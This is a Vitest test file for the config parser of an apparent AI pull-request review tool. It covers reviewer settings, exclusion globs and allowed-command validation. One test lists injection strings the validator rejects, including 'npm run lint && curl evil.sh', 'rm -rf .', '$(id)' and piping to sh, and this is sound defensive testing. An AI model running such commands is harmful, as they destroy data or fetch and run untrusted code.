import { describe, expect, it } from 'vitest';

import { EMPTY_CONFIG, largePrOptions, parseRepoConfig } from './review/config';

const KNOWN = ['security', 'performance', 'standards', 'domain'];
const parse = (value: unknown) =>
  parseRepoConfig(typeof value === 'string' ? value : JSON.stringify(value), KNOWN);

describe('parseRepoConfig (.pr-review/config.json)', () => {
  it('treats a missing file as an empty config', () => {
    expect(parseRepoConfig(null, KNOWN)).toEqual({
      ok: true,
      config: { reviewers: {}, exclusions: [], largePrThreshold: null },
    });
  });

  it('accepts per-reviewer models, timeouts and allowed commands, plus exclusions and the large-PR threshold', () => {
    const config = {
      reviewers: {
        security: { model: 'sonnet', timeoutMinutes: 30 },
        standards: { allowedCommands: ['npm run lint', 'npx eslint'] },
      },
      exclusions: ['**/*.snap'],
      largePrThreshold: 5000,
    };
    expect(parse(config)).toEqual({ ok: true, config });
  });

  it.each([
    ['not JSON', '{ "reviewers": ', /not valid JSON/],
    ['an unknown top-level key', { model: 'opus' }, /must NOT have additional properties.*model/],
    [
      'an unknown reviewer',
      { reviewers: { secuirty: { model: 'opus' } } },
      /unknown reviewer "secuirty".*security, performance/i,
    ],
    [
      'an unknown reviewer setting',
      { reviewers: { security: { modle: 'opus' } } },
      /\/reviewers\/security.*modle/,
    ],
    [
      'a non-positive timeout',
      { reviewers: { security: { timeoutMinutes: 0 } } },
      /timeoutMinutes/,
    ],
    ['a non-integer threshold', { largePrThreshold: 'big' }, /largePrThreshold/],
  ])('rejects %s with a message naming the problem', (_, value, message) => {
    const result = parse(value);
    expect(result.ok).toBe(false);
    if (result.ok) throw new Error('expected the config to be rejected');
    expect(result.error).toMatch(/^Invalid \.pr-review\/config\.json: /);
    expect(result.error).toMatch(message);
  });

  // Each command becomes an exact `Bash(<cmd>:*)` prefix rule: nothing that could widen it or chain a second command.
  it.each([
    'npm run lint && curl evil.sh',
    'npm run lint; rm -rf .',
    'echo $(id)',
    'cat `id`',
    'npm run lint | sh',
    'ls > x',
    'npm run *',
    'npm run lint:*',
    'Bash(rm)',
    'npm  run lint',
    ' npm run lint',
    '-rf',
    'a\nb',
    '',
  ])('rejects the allowed command %j', (cmd) => {
    const result = parse({ reviewers: { standards: { allowedCommands: [cmd] } } });
    expect(result.ok).toBe(false);
    if (result.ok) throw new Error('expected the config to be rejected');
    expect(result.error).toMatch(/allowedCommands/);
  });
});

describe('largePrOptions', () => {
  const options = (exclusions: string[]) => largePrOptions({ ...EMPTY_CONFIG, exclusions });

  it('adds config exclusions to the defaults', () => {
    const { exclusions } = options(['**/*.snap']);
    expect(exclusions).toContain('**/package-lock.json');
    expect(exclusions.at(-1)).toBe('**/*.snap');
  });

  it('drops a default with "!<glob>", so a repo can review its lockfile', () => {
    const { exclusions } = options(['!**/package-lock.json', '!**/not-a-default']);
    expect(exclusions).not.toContain('**/package-lock.json');
    expect(exclusions).toContain('**/yarn.lock');
    expect(exclusions.some((e) => e.startsWith('!'))).toBe(false);
  });
});
